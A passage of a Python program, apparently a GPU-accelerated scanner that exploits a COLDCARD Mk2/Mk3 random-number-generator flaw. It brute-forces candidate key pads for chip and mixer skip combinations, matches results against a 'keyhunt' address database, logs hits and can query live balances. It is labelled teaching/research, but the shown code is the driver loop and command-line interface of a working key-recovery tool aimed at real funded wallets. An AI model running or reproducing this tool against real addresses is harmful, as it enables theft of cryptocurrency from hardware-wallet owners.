            if count <= 0:
                break
            pads = np.arange(pad_start, pad_start + count,
                             dtype=np.uint64).astype(np.uint32)
            hit_count = cp.zeros(1, dtype=cp.uint32)  # 新分配（避开 .fill）
            launch(kern, count,
                   (cp.asarray(pads), np.uint32(args.nn), np.uint32(args.dd),
                    np.uint32(cs), np.uint32(ms), gtab, wwords, woff,
                    db_gpu, np.uint64(n20), hit_count, hits_gpu,
                    np.uint32(MAX_HITS_PER_LAUNCH), np.uint32(count)))
            cnt = int(hit_count.get()[0])   # 同步点
            session += count
            state["total_candidates"] += count
            state["cur_off"] += count
            if cnt:
                n_ret = min(cnt, MAX_HITS_PER_LAUNCH)
                buf = hits_gpu[:n_ret * 3].get().reshape(n_ret, 3)
                if cnt > MAX_HITS_PER_LAUNCH:
                    print(f"[WARN] hit count {cnt} exceeds return limit, only first {n_ret} processed")
                session_hits += process_hits_cc(buf, (cs, ms), args,
                                                db_local, recorder)
                state["hits"] += session_hits - state.pop("_hits_done", 0)
                state["_hits_done"] = session_hits
            if state["cur_off"] >= FULL_PADS:
                state["skips_done"].append(combo_idx)
                state["order_pos"] += 1
                state["cur_off"] = 0
                state["cur_base"] = secrets.randbelow(FULL_PADS) \
                    if state["shuffle"] else 0
                print(f"[OK] skip combo #{combo_idx} (chip={cs},mixer={ms}) "
                      f"finished 2^32 pads, next combo "
                      f"({state['order_pos']}/{len(combos)})")
                save_state(state, args.state)
            now = time.time()
            if now - last_report >= args.report_interval:
                last_report = now
                state["seconds"] += now - seconds_mark
                seconds_mark = now
                save_state(state, args.state)
                el = now - t_start
                rate = session / el if el else 0
                done_all = n_done_combo * FULL_PADS + state["cur_off"]
                frac = done_all / (FULL_PADS * len(combos)) * 100
                print(f"[STATS] combo #{combo_idx} (chip={cs},mixer={ms}) "
                      f"pad {state['cur_off']:,}/{FULL_PADS:,} | session "
                      f"{session:,} cand ({rate / 1e3:.0f} Kcand/s) | total "
                      f"{state['total_candidates']:,} | combo progress {frac:.2f}%"
                      f" | valid hits {session_hits} | {el / 60:.1f} min",
                      flush=True)
    except KeyboardInterrupt:
        print("\n[OK] Ctrl+C received, exiting...")
    finally:
        state["seconds"] += time.time() - seconds_mark
        state.pop("_hits_done", None)
        save_state(state, args.state)
        db_local.close()
    el = time.time() - t_start
    print(f"[OK] summary: session {session:,} candidates"
          f" ({session / max(el, 1) / 1e3:.0f} Kcand/s)"
          f" | history total {state['total_candidates']:,}"
          f" | valid hits {state['hits']} (see {args.out})")


# ----------------------------------------------------------------------
# 入口
# ----------------------------------------------------------------------
def main():
    disable_console_quickedit()
    ap = argparse.ArgumentParser(
        description="COLDCARD Mk2/Mk3 RNG 漏洞 GPU 全空间扫描器（教学/研究）")
    ap.add_argument("--keys-per-launch", type=int, default=1 << 17,
                    help="每次 kernel launch 的候选（pad）数（默认 131072）")
    ap.add_argument("--skips", default="0-30,3103:3135-3195",
                    help="skip 组合：'a-b' 同步模型（chip=mixer）或 "
                         "'c:m'/'c1-c2:m1-m2' 笛卡尔积；默认 "
                         "0-30,3103:3135-3195（后期会话 31 + 首启动 61）")
    ap.add_argument("--shuffle", dest="shuffle", action="store_true",
                    default=True, help="pad 顺序随机化（默认开）")
    ap.add_argument("--no-shuffle", dest="shuffle", action="store_false")
    ap.add_argument("--indices", type=int, default=3,
                    help="每条派生路径扫前几个地址（默认 3）")
    ap.add_argument("--nn", type=int, default=0, help=argparse.SUPPRESS)
    ap.add_argument("--dd", type=int, default=0, help=argparse.SUPPRESS)
    ap.add_argument("--out", default=HITS_FILE, help="命中记录 CSV 文件")
    ap.add_argument("--state", default=STATE_FILE, help="断点续跑状态文件")
    ap.add_argument("--data-dir", default=DATA_DIR, help="keyhunt 地址库目录")
    ap.add_argument("--report-interval", type=float, default=10,
                    help="统计打印间隔秒数（默认 10）")
    ap.add_argument("--reachable", action="store_true", help="reachable pads only (4456448)")
    ap.add_argument("--limit", type=int, default=0,
                    help="本会话扫 N 个候选后停止（默认 0=无限）")
    ap.add_argument("--no-api", action="store_true", help="命中后不查实时余额")
    ap.add_argument("--selftest", action="store_true", help="离线自检（不联网）")
    ap.add_argument("--bench", action="store_true", help="基准模式：不查库")
    ap.add_argument("--bench-db", action="store_true",
                    help="基准模式加载真实地址库，测全流程")
    ap.add_argument("--bench-seconds", type=float, default=20,
                    help="基准模式计时秒数（默认 20）")
    args = ap.parse_args()
    global FULL_PADS
    if args.reachable:
        FULL_PADS = 4456448

    if args.selftest:
        selftest(args)
    elif args.bench:
        bench(args)
    else:
        run_hunt(args)


if __name__ == "__main__":
    main()
